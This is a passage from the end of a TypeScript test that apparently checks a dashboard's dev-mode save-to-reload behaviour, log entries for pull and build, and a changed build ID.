    expect(reload).toMatchObject({ type: 'reload', reason: 'save', files: ['dashboard/App.tsx'] });
    process.stderr.write(`[dev mode] save to reload: ${Date.parse(reload!.t) - wrote} ms\n`);
    const { entries } = await call<{ entries: DevLogEntry[] }>('dev.log', { suiteId: suite.id, types: ['pull', 'build'] });
    expect(entries.map((entry) => entry.type)).toEqual(expect.arrayContaining(['pull', 'build']));
    expect((await call<DashboardInfo>('dashboards.get', { suiteId: suite.id })).buildId).not.toBe(first);
    await service.closeAll();
  });
});
